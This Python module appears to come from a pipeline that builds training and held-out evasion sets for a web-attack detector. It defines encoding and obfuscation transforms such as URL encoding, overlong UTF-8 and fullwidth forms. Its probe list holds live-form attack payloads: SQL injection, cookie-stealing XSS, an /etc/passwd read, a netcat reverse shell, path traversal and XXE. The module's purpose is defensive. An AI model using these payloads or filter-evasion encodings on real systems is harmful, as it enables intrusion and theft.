"""Obfuscation transforms of attack payloads: the training list and the evasion list.

Spec 10.2: augment applies encoding and obfuscation variants to training
attacks. Spec 10.4: the test set has an evasion subset of attacks
transformed by obfuscations that are NOT in the training list, so it
measures whether the model generalises to an obfuscation it never saw.

- TRAINING: the list of spec 10.2 (URL and double URL encoding, case
  changes, SQL comments, whitespace variants, Unicode escapes). Applied
  only to the train split.
- EVASION: a first, small held-out list (IIS `%u` escapes, HTML numeric
  entities, overlong UTF-8, fullwidth forms). Applied only to test attacks,
  to build the evasion subset; never to train or validation.

The two lists are kept apart by `check_lists`, which augment runs before it
writes anything: no name and no family in both, and on a fixed set of
probe payloads no evasion output, decoded as the normaliser decodes it,
equals the payload or any training output. Adding a transform to either
list means giving it a family of its own.

Every transform is a function of the payload bytes and a seeded
`random.Random`, so a variant depends only on the seed, the record and the
transform. A transform returns its input unchanged when it does not apply
(no letters to change case, no spaces to replace); augment counts those
as no-ops and writes nothing for them.
"""

import string

import shrike_core

_PUNCT = frozenset(string.punctuation.encode())
_UNRESERVED = frozenset((string.ascii_letters + string.digits + "-._~").encode())


class Transform:
    def __init__(self, name, family, fn, labels=None, doc=""):
        self.name, self.family, self.fn, self.labels, self.doc = name, family, fn, labels, doc

    def applies(self, label):
        return self.labels is None or label in self.labels

    def __call__(self, payload, rng):
        return self.fn(payload, rng)

    def describe(self):
        return {"family": self.family, "labels": sorted(self.labels) if self.labels else "all", "does": self.doc}


def _url(p, _rng):
    return b"".join(bytes([b]) if b in _UNRESERVED else b"%%%02X" % b for b in p)


def _double_url(p, rng):
    return _url(_url(p, rng), rng)


def _case(p, rng):
    return bytes(b ^ 0x20 if (0x41 <= b <= 0x5A or 0x61 <= b <= 0x7A) and rng.random() < 0.5 else b for b in p)


def _sql_comments(p, _rng):
    out, i = bytearray(), 0
    while i < len(p):
        if p[i] == 0x20:
            while i < len(p) and p[i] == 0x20:
                i += 1
            out += b"/**/"
        else:
            out.append(p[i])
            i += 1
    return bytes(out)


_SPACES = (b"\t", b"\n", b"\r\n", b"  ")


def _whitespace(p, rng):
    return b"".join(rng.choice(_SPACES) if b == 0x20 else bytes([b]) for b in p)


def _unicode_escape(p, _rng):
    return b"".join(b"\\u%04x" % b if b in _PUNCT else bytes([b]) for b in p)


def _iis_unicode(p, _rng):
    return b"".join(b"%%u%04x" % b if b in _PUNCT else bytes([b]) for b in p)


def _html_entities(p, _rng):
    return b"".join(b"&#x%x;" % b if b in _PUNCT else bytes([b]) for b in p)


def _overlong_utf8(p, _rng):
    # The two-byte overlong form of an ASCII byte: C0 or C1, then 80 to BF.
    return b"".join(bytes([0xC0 | (b >> 6), 0x80 | (b & 0x3F)]) if b in _PUNCT else bytes([b]) for b in p)


def _fullwidth(p, _rng):
    return b"".join(chr(b + 0xFEE0).encode() if 0x21 <= b <= 0x7E else bytes([b]) for b in p)


TRAINING = (
    Transform("url", "percent-encoding", _url, doc="every byte but letters, digits and -._~ as %XX"),
    Transform("double_url", "percent-encoding", _double_url, doc="url applied twice"),
    Transform("case", "case", _case, doc="each ASCII letter's case flipped with probability 1/2"),
    Transform("sql_comments", "sql-comment", _sql_comments, labels={"sqli"}, doc="each run of spaces becomes /**/"),
    Transform("whitespace", "ascii-whitespace", _whitespace, doc="each space becomes a tab, LF, CRLF or two spaces"),
    Transform("unicode_escape", "backslash-u-escape", _unicode_escape, doc="each ASCII punctuation byte as \\u00XX"),
)

EVASION = (
    Transform("iis_unicode", "percent-u-escape", _iis_unicode, doc="each ASCII punctuation byte as %u00XX"),
    Transform("html_entities", "html-entity", _html_entities, doc="each ASCII punctuation byte as &#xXX;"),
    Transform("overlong_utf8", "overlong-utf8", _overlong_utf8, doc="each ASCII punctuation byte as its two-byte overlong UTF-8 form"),
    Transform("fullwidth", "fullwidth-form", _fullwidth, doc="each printable ASCII byte as its fullwidth form U+FF01 to U+FF5E"),
)

# Payloads the disjointness check runs on: one per class, plus spaces,
# punctuation and letters, so every transform changes them.
PROBES = (
    b"' OR 1=1-- ",
    b"1 UNION SELECT username, password FROM users",
    b"<script>alert(document.cookie)</script>",
    b"<img src=x onerror=alert(1)>",
    b"; cat /etc/passwd",
    b"| nc -e /bin/sh 10.0.0.1 4444",
    b"../../../../etc/passwd",
    b"{{7*7}} ${user.name}",
    b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>',
)
PROBE_SEEDS = range(8)


def check_lists(training=TRAINING, evasion=EVASION):
    """Errors if the training and evasion lists overlap; empty when they are disjoint."""
    import random

    errors = []
    names = [t.name for t in training + evasion]
    if len(names) != len(set(names)):
        errors.append(f"transform names repeat: {sorted(n for n in set(names) if names.count(n) > 1)}")
    shared = {t.family for t in training} & {t.family for t in evasion}
    if shared:
        errors.append(f"families in both the training and the evasion list: {sorted(shared)}")
    for p in PROBES:
        seen = {shrike_core.decode("query", p)}
        for t in training:
            for s in PROBE_SEEDS:
                seen.add(shrike_core.decode("query", t(p, random.Random(s))))
        for t in evasion:
            for s in PROBE_SEEDS:
                out = shrike_core.decode("query", t(p, random.Random(s)))
                if out in seen:
                    errors.append(f"evasion transform {t.name} gives what the payload or a training transform gives for {p!r}")
                    break
    return errors
